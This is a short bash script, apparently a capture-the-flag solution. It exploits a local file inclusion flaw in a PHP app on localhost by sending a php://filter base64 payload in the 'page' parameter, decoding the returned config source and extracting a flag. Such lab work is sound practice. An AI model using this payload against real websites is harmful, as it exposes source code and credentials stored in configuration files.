#!/usr/bin/env bash
# 16 LFI from a Kali terminal: including config prints nothing (it runs); php://filter base64 returns the source.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5007/index.php
echo "[*] page=config -> $(curl -s -G $U --data-urlencode 'page=config' | wc -c) bytes"
curl -s -G $U --data-urlencode 'page=php://filter/convert.base64-encode/resource=config' | base64 -d | tee /tmp/wk/w16
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w16 | head -1)"
